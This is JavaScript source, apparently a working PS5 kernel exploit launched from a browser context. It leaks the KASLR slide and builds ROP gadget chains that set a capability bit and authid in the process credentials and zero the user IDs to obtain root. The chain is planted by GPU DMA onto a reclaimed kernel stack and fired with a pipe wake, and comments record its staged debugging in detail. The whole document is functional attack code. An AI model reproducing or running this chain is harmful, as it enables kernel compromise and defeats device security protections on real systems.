      // The td_oncpu=NOCPU "fix" (old Phases A/B/B2 + GSAVE/STORE_DW) was REFUTED by WakeupIpiTiming: cpu_switch
      // tail 0x808c21f8 restores td_oncpu:=curcpu BEFORE the hijack ret, and the only td_oncpu->IPI consumer
      // 0x80d2cf6c guards NOCPU => no landmine. Phases A/B/B2 and the G0 path are gone. The REAL crash cause
      // (NOHIJACK-proven on-console) is the post-fire resume skipping mi_switch's tail + leaving the select
      // selfd/seltd cleanup unrun — cured by the StableEpilogue tail below (full 11-qword window restore + 0x80e32b24).
      // r15!=TD at the hijack ret, so DON'T use G0; TD = *(S+0x08) (saved rbx=curthread, §6.1 path-independent; was *(S+0x60)=r13=caller-dependent). C=S-0x400.
      // -- Phase C: rax = TD = *(S+0x08)=curthread, then ucred --
      g(G_LEARAX), g(GPC), 0x3f8n, g(GADD), g(GDEREF),  // [0..4] §6.1 fix: rax=S-0x3f0 ; +0x3f8=S+0x08 ; rax=*(S+0x08)=rbx=curthread (path-indep TD; was 0x450n=*(S+0x60)=r13=caller-dep => _sleep-park panic)
      g(GPC), 0x140n, g(GADD), g(GDEREF),               // [5..8]   rax=TD+0x140 ; rax=*(..)=ucred
      g(GPC), 0x60n, g(GADD),                           // [9..11]  rax=ucred+0x60
      g(GPC), 0x4000000000000000n, g(GOR),              // [12..14] *(ucred+0x60)|=1<<62  => CAP-62 SET ; rax=ucred+0x60
      // AUTHID: *(ucred+0x58)=0x480100000000002c (GST writes [rax+0x60]; rax=ucred-0x08)
      g(GPC), 0xFFFFFFFFFFFFFF98n, g(GADD),             // [15..17] rcx=-0x68 ; rax=ucred-0x08
      g(GPC), 0x480100000000002cn, g(GST),              // [18..20] *(ucred+0x58)=authid ; rax=ucred-0x08
      // ROOT (kR/W proof): zero cr_uid(0x04)+cr_ruid(0x08) => getuid()==0 (GST qword zeroes 0x04..0x0b; rax=ucred-0x5c)
      g(GPC), 0xFFFFFFFFFFFFFFACn, g(GADD),             // [21..23] rcx=-0x54 ; rax=ucred-0x5c
      g(GPC), 0n, g(GST),                               // [24..26] *(ucred+0x04)=0 => cr_uid=cr_ruid=0  ROOT
      // === StableEpilogue 2026-12-17 (spec §2 — the hard-lock cure; REPLACES the old 0x80e472c7/G_RESUME re-park) ===
      // The old re-park bounced into sleepq_catch_signals partway (0x80e472c7), SKIPPING mi_switch's sched-accounting
      // tail; worse, forcing the resume left the select selfd/seltd cleanup unrun => dangling-selfd UAF => delayed
      // HARD-LOCK. Fix = restore the FULL 11-qword window [S+0x30..S+0x80] INCLUSIVE and replay the TRUE natural wake.
      //  - Correction A (off-by-one): [S+0x80]=0x80e4710c+slide is a LIVE RA (ret @0x80e473ce consumes it on the
      //    unwind). Restore ALL 11 (not "10 / [S+0x30..S+0x80)"). The ENTRY plant writes only [S+0x30]/[S+0x38]
      //    (0x10) so nothing >=[S+0x80] is clobbered, but we save+restore it anyway (belt-and-suspenders).
      //  - Correction B (r13): r13=curthread is delivered by restoring [S+0x60] (INSIDE the window) — the natural
      //    pop r13<-[S+0x60] @0x80e473c7 reloads it before any use; no out-of-scope pop-r13 gadget needed. (And
      //    cpu_switch already ran at the live wake, so r13 is also still live in-register; the body touches no r13.)
      //  - Correction A resume: pop rsp<-S (0x8049974a); ret pops the PRISTINE [S]=0x80e32b24+slide => rsp=S+8 =>
      //    FULL mi_switch tail -> sleepq_catch_signals -> kern_select selfd cleanup -> userland. UAF cured, re-park.
      //  - Correction C: body+restore+resume run with IF=0 holding the spin thread-lock => branch/fault/lock/sti-free.
      //    All gadgets .text delta-0. Index-INDEPENDENT (absolute S-base) => SFWRITES shift needs no delta recompute.
      // poc_run2 patches SVA_M30_MAGIC=S-0x30, SVA_MAGIC=S, SAVEDk=DST[0x34e8+8k] (pristine window). C=S-0x400.
      // [S+0x40] (window k=2) is a dead F-local SKIPPED by `add rsp,0x18` on the unwind => it carries the 0xC0DE
      // body-ran marker (HITGATE SENT) instead of its don't-care original; the other 10 restore to pristine.
      g(G_POPRAX), SVA_M30_MAGIC,                               // rax = S-0x30 (absolute; patched per-fire)
      g(GPC), (SAVED_BASE | 0n), g(GST),                        // [S+0x30] = saved0 (=0x80e472c7+slide, sole control cell; plant clobbered it)
      g(GPC), 0x8n, g(GADD), g(GPC), (SAVED_BASE | 1n), g(GST), // rax=S-0x28 ; [S+0x38] = saved1 (dead local; plant left C here)
      g(GPC), 0x8n, g(GADD), g(GPC), 0xC0DEn, g(GST),           // rax=S-0x20 ; [S+0x40] = 0xC0DE body-ran marker (dead local, add-rsp-skipped)
      g(GPC), 0x8n, g(GADD), g(GPC), (SAVED_BASE | 3n), g(GST), // rax=S-0x18 ; [S+0x48] = saved3 (dead local)
      g(GPC), 0x8n, g(GADD), g(GPC), (SAVED_BASE | 4n), g(GST), // rax=S-0x10 ; [S+0x50] = saved4 (pristine rbx)
      g(GPC), 0x8n, g(GADD), g(GPC), (SAVED_BASE | 5n), g(GST), // rax=S-0x08 ; [S+0x58] = saved5 (pristine r12)
      g(GPC), 0x8n, g(GADD), g(GPC), (SAVED_BASE | 6n), g(GST), // rax=S      ; [S+0x60] = saved6 (=curthread/TD; natural pop r13<-[S+0x60] => Correction B)
      g(GPC), 0x8n, g(GADD), g(GPC), (SAVED_BASE | 7n), g(GST), // rax=S+0x08 ; [S+0x68] = saved7 (pristine r14)
      g(GPC), 0x8n, g(GADD), g(GPC), (SAVED_BASE | 8n), g(GST), // rax=S+0x10 ; [S+0x70] = saved8 (pristine r15)
      g(GPC), 0x8n, g(GADD), g(GPC), (SAVED_BASE | 9n), g(GST), // rax=S+0x18 ; [S+0x78] = saved9 (pristine rbp)
      g(GPC), 0x8n, g(GADD), g(GPC), (SAVED_BASE | 10n), g(GST),// rax=S+0x20 ; [S+0x80] = saved10 (=0x80e4710c+slide, LIVE RA; Correction A off-by-one)
      g(G_POPRSP), SVA_MAGIC,                                   // rsp = S (absolute) ; ret pops PRISTINE [S]=0x80e32b24+slide => rsp=S+8 => full natural wake
    ];
    // ROUTE B: fill the STAGE-ARENA scratch (FREE write64 DataView writes, 0 syscalls) mirroring the WBUF plant
    // layout (scratch+0 = ENTRY, scratch+0x100 = BODY). The park-pipe copy emitted earlier (write+read) bulk-copies
    // this 0x500-byte image to WBUF in 2 syscalls. malloc zeroed scratch, so the ENTRY..BODY gap and the tail stay
    // zero => WBUF is byte-identical to the old per-cell st() plant (a fresh MAP_ANON WBUF is zero too).
    for (let i = 0; i < ENTRY.length; i++) write64(COPY_SCRATCH + i * 8, ENTRY[i]);
    for (let i = 0; i < BODY.length; i++) write64(COPY_SCRATCH + 0x100 + i * 8, BODY[i]);
    // write 1: entry pivot -> [S+0x30]
    c.push(st(CMDW + 0x00n, (dmah << 32n) | header));
    c.push(st(CMDW + 0x08n, WBUF));
    c.push(st(CMDW + 0x10n, P + WOFF + 0x30n));
    c.push(st(CMDW + 0x18n, BigInt(ENTRY.length * 8)));
    // write 2: C body -> [C] = [S-0x400]
    c.push(st(CMDW2 + 0x00n, (dmah << 32n) | header));
    c.push(st(CMDW2 + 0x08n, WBUF + 0x100n));
    c.push(st(CMDW2 + 0x10n, P + WOFF - 0x400n));
    c.push(st(CMDW2 + 0x18n, BigInt(BODY.length * 8)));
  }
  // READ packet in CMD: src=P, dst=DST, size=DMALEN
  c.push(st(CMD + 0x00n, (dmah << 32n) | header));
  c.push(st(CMD + 0x08n, P));
  c.push(st(CMD + 0x10n, DST));
  c.push(st(CMD + 0x18n, BigInt(DMALEN)));
  c.push(ioc);       // read before wake: BATCH1 captures the reclaimed select frame (leak + fire)
  // PLANT-GATE SPLIT: BATCH1 keeps only the mprotect flip (LATEGPUW) + GPU read (ioc) + the harmless CPU-built
  // CMDW/CMDW2/WBUF packet contents. The ENTRY/BODY plant submits AND the wake both happen in BATCH2 (poc_run2,
  // boot.js pass 3), ONLY on the CLEAN path. On NOFRAME, poc_run2 returns [] => no open/plant, no wake => no panic.
  return c;
}

// BATCH 2 (boot.js pass 3, same in-loop c1 / boot depth; runs at boot depth, NOT poc_main depth). Reads
// DST[0x34b8]/[0x34e8] (written by BATCH1's GPU read), plants the ENTRY/BODY onto the reclaimed kstack and
// fires the bare pipe-wake ONLY on a CLEAN current-boot select frame; on NOFRAME it returns [] (no wake, no panic).
function poc_run2() {
  if (!TERMTEST || !DOFIRE || NOWAKE) return [];
  const d = Number(DST);
  const qq = (o) => { const lo = u32(read32(d + o)); const hi = u32(read32(d + o + 4)); return hi.toString(16).padStart(8, '0') + lo.toString(16).padStart(8, '0'); };
  const bb = (o) => BigInt('0x' + qq(o));
  // Two-point CLEAN gate using slots the BATCH1 plant does NOT overwrite: [S]=0x34b8 (mi_switch RA) and
  // [S+0x80]=0x3538 (wrapper RA 0x80e4710c). BUG FIX (NoframePlantMechanism): the old check used [S+0x30]=0x34e8
  // which the ENTRY plant overwrites with G_LEARAX => it ALWAYS failed => gate was ALWAYS MISS => wake never fired
  // even on a CLEAN reclaim. The ENTRY plant covers only [S+0x30..0x58]; [S]=0x34b8 and [S+0x80]=0x3538 are pristine.
  const wantS    = (0xffffffff80e32b24n + SLIDE) & 0xffffffffffffffffn;   // [S] mi_switch saved RA
  const wantSP80 = (0xffffffff80e4710cn + SLIDE) & 0xffffffffffffffffn;   // [S+0x80] wrapper return (NOT planted-over)
  const sVal = bb(0x34b8), sp80 = bb(0x3538);
  const clean = sVal === wantS && sp80 === wantSP80;
  if (!clean) {
    beacon_sync('FIRE', 'BATCH2 gate=MISS -> wake SKIPPED (S=' + sVal.toString(16) + ' wantS=' + wantS.toString(16) + ' SP80=' + sp80.toString(16) + ' wantSP80=' + wantSP80.toString(16) + ')');
    return [];
  }
  beacon_sync('FIRE', 'BATCH2 gate=CLEAN|S=' + sVal.toString(16) + ' -> checking plant landed');
  // PLANT-LANDED GATE (safety-critical 2026-12-17): the frame CLEAN gate above only proves the reclaim+slide; it
  // does NOT prove the arena->WBUF plant copy landed. If the UDP self-loopback copy returned short/EAGAIN, WBUF is
  // ZERO and submitting it would DMA zeros into the hijack cell [S+0x30] => the woken thread rets 0 => KERNEL PANIC
  // (exactly the console reboot observed). So before ANY plant submit / wake, require BOTH: the captured recvfrom
  // length == 0x500 AND WBUF[0] == ENTRY[0] (=G_POPRSP+slide, never 0). On failure ABORT (return []): no submit, no
  // wake => parked threads stay parked = safe MISS, never a zero-fire panic.
  // PLANT-SOURCE GATE (relocated 2026-12-17): the arena->WBUF copy now runs INSIDE this batch (chain head below), so
  // the old build-time COPYLEN/WBUF[0] read cannot observe it. The UDP-era short/EAGAIN failure that gate guarded
  // cannot occur with the SYNCHRONOUS UNIX socketpair (0x500 < sockbuf => write never short, read returns all queued);
  // the real failure mode is bad fds, already gated by poc_copy_resolve. Require COPY_FDS resolved before any
  // plant/wake; if null, emit nothing (no copy, no plant, no wake) => parked threads stay parked = safe MISS.
  if (!COPY_FDS) {
    beacon_sync('FIRE', 'BATCH2 no COPY_FDS (socketpair resolve failed) -> ABORT (no plant, no wake, SAFE MISS)');
    return [];
  }
  beacon_sync('FIRE', 'BATCH2 gate=CLEAN + COPY_FDS ok -> copy then plant then wake');
  // PER-FIRE PATCH: read this reclaim's frame base S (= DST[0x34e0]-0x78) from the GPU-read frame, then scan the
  // WBUF body for the magics (C_MAGIC + the StableEpilogue SVA/SAVED placeholders) and compute their real kstack
  // VAs. The restores are applied by store_rax ROP descriptors pushed at the FRONT of plan2 (store_rax CAN write
  // WBUF — read-only read32 reaches it, write64 would throw), firing BEFORE the plant so iocW2 DMA-copies the
  // patched ENTRY/BODY onto the kstack.
  const restore_pairs = [];
  {
    // LITERAL-C pivot: ENTRY[1]=C_MAGIC @ WBUF+8 => C = S-0x400. StableEpilogue ROOT body also patches SVA_M30_MAGIC
    // (=S-0x30, restore base), SVA_MAGIC (=S, resume pop rsp) and SAVEDk (=DST[0x34e8+8k], the 11 pristine window
    // originals [S+0x30..S+0x80]). S = DST[0x34e0]-0x78 (K=0x78, FrameK1/K2 convergent: [S+0x28]_value = RBP_scs = S+0x78).
    const Sval = (bb(0x34e0) - 0x78n) & 0xffffffffffffffffn;   // S's kstack VA (frame base)
    const Cval = (Sval - 0x400n) & 0xffffffffffffffffn;        // body kstack VA = pivot target
    const wb = Number(COPY_SCRATCH);   // scan the PREFILLED arena source (WBUF is EMPTY until the fire-time copy). Same 0x500 layout; the st(WBUF+off,...) WRITES below stay on WBUF and land after the copy.
    const r64 = (abs) => (BigInt(u32(read32(abs + 4))) << 32n) | BigInt(u32(read32(abs)));
    let nc = 0, nr = 0;
    for (let off = 0x0; off < 0x500; off += 8) {   // ENTRY @ WBUF+0 (C_MAGIC at +8) + body @ WBUF+0x100 (0x500 covers the ~94-cell StableEpilogue body, +SFWRITES slack; WBUF mmap=0x4000)
      const v = r64(wb + off);
      if (v === C_MAGIC) { restore_pairs.push([off, Cval]); nc++; }
      else if (v === SVA_MAGIC) { restore_pairs.push([off, Sval]); nr++; }                                   // StableEpilogue resume: rsp<-S
      else if (v === SVA_M30_MAGIC) { restore_pairs.push([off, (Sval - 0x30n) & 0xffffffffffffffffn]); nr++; } // StableEpilogue restore base: rax=S-0x30
      else if ((v & 0xffffffffffffff00n) === SAVED_BASE) { const k = Number(v & 0xffn); restore_pairs.push([off, bb(0x34e8 + k * 8)]); nr++; } // pristine [S+0x30+8k]
    }
    // BODY-LANDED SAMPLE (2026-12-18): snapshot the PATCHED body cells 0,1,2 and the TAIL (last nonzero cell =
    // SVA_MAGIC -> S, so a short/truncated DMA cannot pass), magics resolved exactly as the WBUF patches resolve
    // them, keyed by DST offset (C == DST+0x30b8). poc_body_verify compares these to a post-plant GPU re-read.
    const resolveMagic = (v) => v === C_MAGIC ? Cval
      : v === SVA_MAGIC ? Sval
      : v === SVA_M30_MAGIC ? ((Sval - 0x30n) & 0xffffffffffffffffn)
      : (((v & 0xffffffffffffff00n) === SAVED_BASE) ? bb(0x34e8 + Number(v & 0xffn) * 8) : v);
    let lastIdx = -1;
    for (let i = 0; i < 0x80; i++) { if (r64(wb + 0x100 + i * 8) !== 0n) lastIdx = i; }
    BODY_CHK = [];
    FIRE_S = Sval;
    for (const i of (lastIdx >= 3 ? [0, 1, 2, lastIdx] : [0])) BODY_CHK.push([0x30b8 + i * 8, resolveMagic(r64(wb + 0x100 + i * 8))]);
    beacon_sync('FIRE', 'BATCH2 pivot C=' + Cval.toString(16) + '(x' + nc + ') S=' + Sval.toString(16) + ' restores=' + nr + ' [S+0x30]orig=' + bb(0x34e8).toString(16) + ' [S+0x80]orig=' + bb(0x3538).toString(16) + ' [S+0x28]=' + bb(0x34e0).toString(16));
    // PLANT-TEMPLATE GATE (2026-12-17): if the scan found no pivot/restore magics the plant is empty -> firing would
    // panic (the observed restores=0 panic). ABORT (no plant-submit, no wake) => parked threads stay parked = safe MISS.
    if (nc === 0 || nr === 0) {
      beacon_sync('FIRE', 'BATCH2 PLANT-TEMPLATE EMPTY (nc=' + nc + ' nr=' + nr + ') -> ABORT (no plant, no wake, SAFE MISS)');
      return [];
    }
  }
  const t = native_context.targets;
  const sc = (id, args, extra) => Object.assign({ rax: id, address: t.syscall_wrapper, args: args }, extra || {});
  const st = (addr, val) => ({ rax: val, address: t.store_rax, args: [addr] });
  const c = [];
  // ARENA->WBUF PLANT COPY (relocated from BATCH1): ship the 0x500 ENTRY/BODY base image from COPY_SCRATCH to WBUF via
  // the synchronous UNIX socketpair resolved by poc_copy_resolve. MUST precede the PIVOT-C patches below (which
  // overwrite specific WBUF cells with per-reclaim VAs) and the iocW/iocW2 plant-submit. COPY_FDS is non-null here
  // (gated above). store_abs COPYLEN keeps the recv length for a post-fire diagnostic.
  c.push(sc(SYSCALL.write, [COPY_FDS.wfd, COPY_SCRATCH, 0x500]));                 // arena -> peer sockbuf
  c.push(sc(SYSCALL.read, [COPY_FDS.rfd, WBUF, 0x500], { store_abs: [COPYLEN] })); // sockbuf -> WBUF base image
  // PIVOT-C PATCH: overwrite C_MAGIC in the WBUF ENTRY with this reclaim's body kstack VA C via store_rax ROP writes
  // (write64 can't — WBUF is outside the stage arena). MUST precede iocW (the ENTRY plant).
  for (const [off, val] of restore_pairs) c.push(st(WBUF + BigInt(off), val));
  // BODY-LANDED PROBE (live gate 2026-12-18): plant ONLY the BODY image at C=S-0x400 and GPU-re-read P->DST so
  // poc_body_verify() can PROVE it landed before BATCH3 plants the ENTRY pivot and wakes. A lone BODY is INERT:
  // nothing in the kernel reaches C until ENTRY[0]=G_POPRSP pivots rsp there, and ENTRY stays pristine here, so a
  // miss (or a page unload before BATCH3) just unwinds the thread naturally => SAFE, no teardown panic. The sampled
  // DST cells are witness-scrubbed first: if the re-read never lands they still read BODYCHK_SENTINEL, which is
  // distinct from both a landed and a missed plant. BATCH3 still re-submits iocW2, so the BODY is re-planted fresh
  // immediately before the wake (this probe only proves the DMA path reaches C with the patched image).
  if (BODYGATE && BODY_CHK.length) {
    for (const [off] of BODY_CHK) c.push(st(DST + BigInt(off), BODYCHK_SENTINEL));
    const gcp2 = malloc(16); write_string(gcp2, '/dev/gc');
    const mkib2 = (cmdbuf) => {
      const ibd = malloc(16); write32(ibd + 0, 0xc0023f00); write64(ibd + 4, cmdbuf); write32(ibd + 0xc, 7);
      const a = malloc(16); write32(a + 0, 0); write32(a + 4, 1); write64(a + 8, BigInt(ibd)); return a;
    };
    const iocB = sc(SYSCALL.ioctl, [0, 0xc0108102, mkib2(CMDW2)]);   // BODY  -> [C]      (CMDW2 packet built in BATCH1)
    const iocR = sc(SYSCALL.ioctl, [0, 0xc0108102, mkib2(CMD)]);     // re-read P -> DST  (CMD packet built in BATCH1)
    c.push(sc(SYSCALL.open, [gcp2, O_RDWR, 0], { forward: [{ to: iocB, arg: 0 }, { to: iocR, arg: 0 }] }));
    c.push(iocB);
    c.push(st(TSBUF + 0x00n, 0n));
    c.push(st(TSBUF + 0x08n, 100000000n));
    c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                       // GPU-settle: the BODY DMA-write lands at C
    c.push(iocR);
    c.push(st(TSBUF + 0x08n, 100000000n));
    c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                       // GPU-settle: the re-read lands in DST before the JS gate reads it
  }
  // BATCH2 ENDS HERE (3-batch split 2026-12-17; BODY probe added 2026-12-18): copy + PIVOT-C patches + the INERT
  // BODY probe-plant/re-read only. NO ENTRY plant / NO wake. The ENTRY plant-submit (iocW) + pipe-wake + root proof
  // + munmap stay in BATCH3 (poc_run3, pass 4), gated on poc_wbuf_verify()'s WBUF_LANDED AND poc_body_verify()'s
  // BODY_LANDED between pass 3 and pass 4 -- the wake never fires unless the copy to WBUF AND the DMA to C both
  // provably landed. WBUF/DST persist (MAP_ANON) across the pass to BATCH3.
  return c;
}

// poc_step: boot.js tests `typeof poc_step === 'function'` to drive its own branch loop; keep this symbol as an inert stub.
// Between pass 3 (BATCH2) and pass 4 (BATCH3): PROVE the socketpair copyout to WBUF landed before the wake can fire.
// WBUF[0] is ENTRY[0]=G_POPRSP+slide, written ONLY by the copy (never a PIVOT-C patch), so it is a true copy witness;
// COPYLEN holds the read() rax. Sets WBUF_LANDED and beacons the actual values so we can SEE whether copyout works.
function poc_wbuf_verify() {
  WBUF_LANDED = false;
  if (!TERMTEST || !DOFIRE || NOWAKE) return;
  const wb0 = (BigInt(u32(read32(Number(WBUF) + 4))) << 32n) | BigInt(u32(read32(Number(WBUF))));
  const rxlen = u32(read32(Number(COPYLEN)));
  const wantE0 = (G_POPRSP + SLIDE) & 0xffffffffffffffffn;
  WBUF_LANDED = (rxlen === 0x500 && wb0 === wantE0);
  beacon_sync('FIRE', 'WBUF-LANDED=' + (WBUF_LANDED ? 'YES' : 'NO') + ' recvlen=0x' + rxlen.toString(16) + '(want 0x500) WBUF[0]=0x' + wb0.toString(16) + '(want 0x' + wantE0.toString(16) + ')'); flush_beacons();
}

// Between pass 3 (BATCH2) and pass 4 (BATCH3): PROVE the BODY actually landed at C=S-0x400 in THIS live fire.
// BATCH2's probe planted the (inert) BODY and GPU-re-read P->DST, so the sampled DST cells now hold real post-plant
// kstack content. Require ALL of: every sampled cell == the patched image value (incl. the tail => full-length DMA),
// no leftover BODYCHK_SENTINEL (=> the re-read itself landed), and the frame is still the SAME pristine parked frame
// ([S], [S+0x80], rbp==S+0x78). Any failure leaves BODY_LANDED=false => poc_run3 aborts BEFORE the ENTRY plant, so
// the frame stays pristine and the parked threads unwind naturally = SAFE MISS instead of a wake panic.
function poc_body_verify() {
  BODY_LANDED = false;
  if (!TERMTEST || !DOFIRE || NOWAKE) return;
  if (!BODYGATE) { BODY_LANDED = WBUF_LANDED; beacon_sync('FIRE', 'BODY-LANDED gate DISABLED (BODYGATE=false) -> inherit WBUF_LANDED=' + WBUF_LANDED); flush_beacons(); return; }
  if (!WBUF_LANDED) { beacon_sync('FIRE', 'BODY-LANDED=NO (WBUF never landed => BATCH2 planted nothing)'); flush_beacons(); return; }
  if (!BODY_CHK.length) { beacon_sync('FIRE', 'BODY-LANDED=NO (no BODY_CHK sample => BATCH2 built no plant)'); flush_beacons(); return; }
  const d = Number(DST);
  const q = (o) => (BigInt(u32(read32(d + o + 4))) << 32n) | BigInt(u32(read32(d + o)));
  const M = 0xffffffffffffffffn;
  let ok = true, stale = 0;
  const parts = [];
  for (const [off, want] of BODY_CHK) {
    const got = q(off);
    if (got === BODYCHK_SENTINEL) stale++;
    if (got !== want) ok = false;
    parts.push('0x' + off.toString(16) + '=' + got.toString(16) + '(want ' + want.toString(16) + ')');
  }
  const fS = q(0x34b8), fRA = q(0x3538), fRbp = q(0x34e0);
  const wantRbp = (FIRE_S + 0x78n) & M;
  const frameOK = fS === ((0xffffffff80e32b24n + SLIDE) & M) && fRA === ((0xffffffff80e4710cn + SLIDE) & M) && fRbp === wantRbp;
  BODY_LANDED = ok && frameOK;
  const why = !ok ? (stale === BODY_CHK.length ? 'NO(READBACK-STALE: GPU re-read never landed)' : (stale ? 'NO(PARTIAL-READBACK)' : 'NO(PLANT-MISS)')) : (frameOK ? 'YES' : 'NO(FRAME-MOVED)');
  beacon_sync('FIRE', 'BODY-LANDED=' + why + ' | cells ' + parts.join(' ') + ' | frame S=' + fS.toString(16) + ' RA=' + fRA.toString(16) + ' rbp=' + fRbp.toString(16) + '(want ' + wantRbp.toString(16) + ')');
  flush_beacons();
}

// BATCH 3 (boot.js pass 4): GPU plant-submit (WBUF already holds the verified ENTRY/BODY) + GPU-settle + pipe-wake +
// root proof + stale-PTE munmap. Gated on WBUF_LANDED: if the copyout did not land, return [] => BATCH3 fires only
// the getpid baseline = safe MISS (no plant, no wake, no garbage-frame panic). Submit/settle/wake order + timings
// are unchanged from the old BATCH2 tail.
function poc_run3() {
  if (!TERMTEST || !DOFIRE || NOWAKE) return [];
  if (!WBUF_LANDED) { beacon_sync('FIRE', 'BATCH3 WBUF-NOT-LANDED -> ABORT (no plant, no wake, SAFE MISS)'); flush_beacons(); return []; }
  if (!BODY_LANDED) { beacon_sync('FIRE', 'BATCH3 BODY-NOT-LANDED -> ABORT (no ENTRY plant, no wake, SAFE MISS: frame pristine, BODY@C inert)'); flush_beacons(); return []; }
  const t = native_context.targets;
  const sc = (id, args, extra) => Object.assign({ rax: id, address: t.syscall_wrapper, args: args }, extra || {});
  const st = (addr, val) => ({ rax: val, address: t.store_rax, args: [addr] });
  const gcpath = malloc(16); write_string(gcpath, '/dev/gc');
  const mkib = (cmdbuf) => {
    const ibd = malloc(16); write32(ibd + 0, 0xc0023f00); write64(ibd + 4, cmdbuf); write32(ibd + 0xc, 7);
    const arg = malloc(16); write32(arg + 0, 0); write32(arg + 4, 1); write64(arg + 8, BigInt(ibd)); return arg;
  };
  const argW = mkib(CMDW), argW2 = mkib(CMDW2);
  const iocW = sc(SYSCALL.ioctl, [0, 0xc0108102, argW]);
  const iocW2 = sc(SYSCALL.ioctl, [0, 0xc0108102, argW2]);
  const wkbuf = malloc(16); write64(wkbuf, 0x4141414141414141n);
  const c = [];
  c.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: [{ to: iocW, arg: 0 }, { to: iocW2, arg: 0 }] }));
  c.push(iocW);                                             // plant ENTRY -> [S+0x30]
  c.push(iocW2);                                            // plant BODY  -> [C]
  c.push(st(TSBUF + 0x00n, 0n));
  c.push(st(TSBUF + 0x08n, 100000000n));
  c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                  // GPU-settle: DMA-write lands on the parked kstack BEFORE the wake
  c.push(sc(SYSCALL.write, [PIPEFD + 1, wkbuf, 1]));          // bare pipe wake — thread now wakes on the PLANTED frame
  c.push(st(TSBUF + 0x00n, 0n));
  c.push(st(TSBUF + 0x08n, 300000000n));
  c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                  // 300ms dwell
  c.push(sc(SYSCALL.getuid, [], { store_abs: [DIAG + 0x808n] }));   // root proof (cr_ruid)
  c.push(sc(SYSCALL.cap62_oracle, [0, 0], { store_abs: [DIAG + 0x818n] }));  // cap62 oracle (22=ran)
  c.push(sc(SYSCALL.munmap, [P, SZ]));                        // FIX A: kill the stale userland GPU PTE for P post-reclaim
  return c;
}

function poc_step() {
  return null;
}

function poc_main() {
  try {
    const d = Number(DST);
    if (TERMTEST) {
      const qq = (o) => { const lo = u32(read32(d + o)); const hi = u32(read32(d + o + 4)); return hi.toString(16).padStart(8, '0') + lo.toString(16).padStart(8, '0'); };
      const bb = (o) => BigInt('0x' + qq(o));
      const S = bb(0x34b8), sqRA = bb(0x34e8);                       // cpu_switch RA + sleepq RA from the reclaimed frame
      const rtSlide = S - 0xffffffff80e32b24n;                       // runtime KASLR slide (low offset)
      const frameOK = (S >> 32n) === 0xffffffffn && (sqRA - 0xffffffff80e472c7n) === rtSlide;  // two-point consistency gate
      if (!DOFIRE) {
        // SELF-HEAL leak pass - NEVER fires. A good reclaim needs a FRESH HEAP, which only a host-driven
        // Circle->Cross re-entry of the User's Guide gives (location.reload() reuses the stale heap => the
        // reclaim keeps missing). So this pass only arms sessionStorage (cleared on reboot => a stale slide
        // can never fire); the HOST drives the Circle->Cross reload.
        // F12 DETERMINISTIC slide (independent of the kstack reclaim): parse RTREPLY -> author marker (ff 1c)
        // -> r15 @author+0xa8 = &__stack_chk_guard+slide => K. Store K (the fire + the exact reclaim gate use it).
        const rdF = Number(RTREPLY);
        const fb = new Uint8Array(0x800);
        for (let i = 0; i < 0x800; i += 4) { const w = u32(read32(rdF + i)); fb[i] = w & 0xff; fb[i + 1] = (w >> 8) & 0xff; fb[i + 2] = (w >> 16) & 0xff; fb[i + 3] = (w >> 24) & 0xff; }
        let auF = -1;
        for (let i = RTM_HDR_F; i + 1 < 0x800; i++) { if (fb[i] === 0xff && fb[i + 1] === 0x1c) { auF = i; break; } }
        let K = 0n;
        if (auF >= 0) { let r15 = 0n; for (let k = 7; k >= 0; k--) r15 = (r15 << 8n) | BigInt(fb[auF + 0xa8 + k] | 0); K = (r15 - GUARD_UNSLID) & 0xffffffffffffffffn; }
        const kOK = auF >= 0 && (K >> 32n) === 0n && (K & 0xffffn) === 0xc8f0n;   // valid slide: 32-bit, image-fixed low16=0xc8f0
        // RECLAIM classification vs the INDEPENDENT F12 slide K: CLEAN (frame exactly matches K) | PARTIAL
        // (frame internally consistent but wrong slide = the case-c that hangs a live fire) | NOFRAME.
        const reclaimCls = !frameOK ? 'NOFRAME' : (rtSlide === K ? 'CLEAN' : 'PARTIAL');
        if (kOK) {
          try { localStorage.setItem('ps5slide', K.toString()); } catch (e) {}   // store fresh K unconditionally (FORCELEAK clears stale at load start)
          beacon('F12SLIDE', 'F12=OK K=0x' + K.toString(16) + ' | RECLAIM=' + reclaimCls + ' (frame rtSlide=0x' + rtSlide.toString(16) + ' frameOK=' + frameOK + ')'); flush_beacons();
          // K-VERIFY (non-crashing): if K=0x78 is right, Sva=bb(0x34e0)-0x78 and the saved-rbp chain walks cleanly
          // UP the frame ([S+0x28]=>0x3530=>higher...). If K is wrong, pageBase is off and the 2nd+ link goes BAD.
          if (frameOK) {
            const M = 0xffffffffffffffffn;
            const Sva = (bb(0x34e0) - 0x78n) & M, pageBase = (Sva - 0x34b8n) & M;
            let chain = [], off = 0x34e0, cur = bb(0x34e0), steps = 0;
            while (steps < 7) {
              const tgt = (cur - pageBase) & M;
              if (tgt >= BigInt(DMALEN) || (tgt & 0x7n) !== 0n) { chain.push('0x' + off.toString(16) + '->BAD(' + (cur & 0xffffffffn).toString(16) + ')'); break; }
              chain.push('0x' + off.toString(16) + '=>0x' + tgt.toString(16));
              const nxt = Number(tgt); if (nxt === off) break; off = nxt; cur = bb(off); steps++;
            }
            beacon('KVERIFY', 'K=0x78 Sva=' + (Sva & 0xffffffffn).toString(16) + ' pb=' + (pageBase & 0xffffffffn).toString(16) + ' | rbp-chain ' + chain.join(' ')); flush_beacons();
          }
        } else {
          beacon('F12SLIDE', 'F12=MISS author=' + auF + ' K=0x' + K.toString(16) + ' | RECLAIM=' + reclaimCls + ' (frame rtSlide=0x' + rtSlide.toString(16) + ')'); flush_beacons();
        }
        // WAKE-FD CHECK: the fire wake is hardcoded write(PIPEFD+1); park selects on PIPEFD. If the real pipe
        // rfd != PIPEFD, the wake hits the wrong fd and the hijacked thread NEVER runs the ENTRY (=> SENT never
        // 0xC0DE, panic at teardown). RFD holds the store_abs'd real rfd from pipe().
        try {
          const _rfd = u32(read32(Number(RFD)));
          if (_rfd > 2 && _rfd < 1024) { try { localStorage.setItem('ps5rfd', String(_rfd)); } catch (e) {} }   // persist so the NEXT load's park+wake use the real fd (auto-detect, never hardcode)
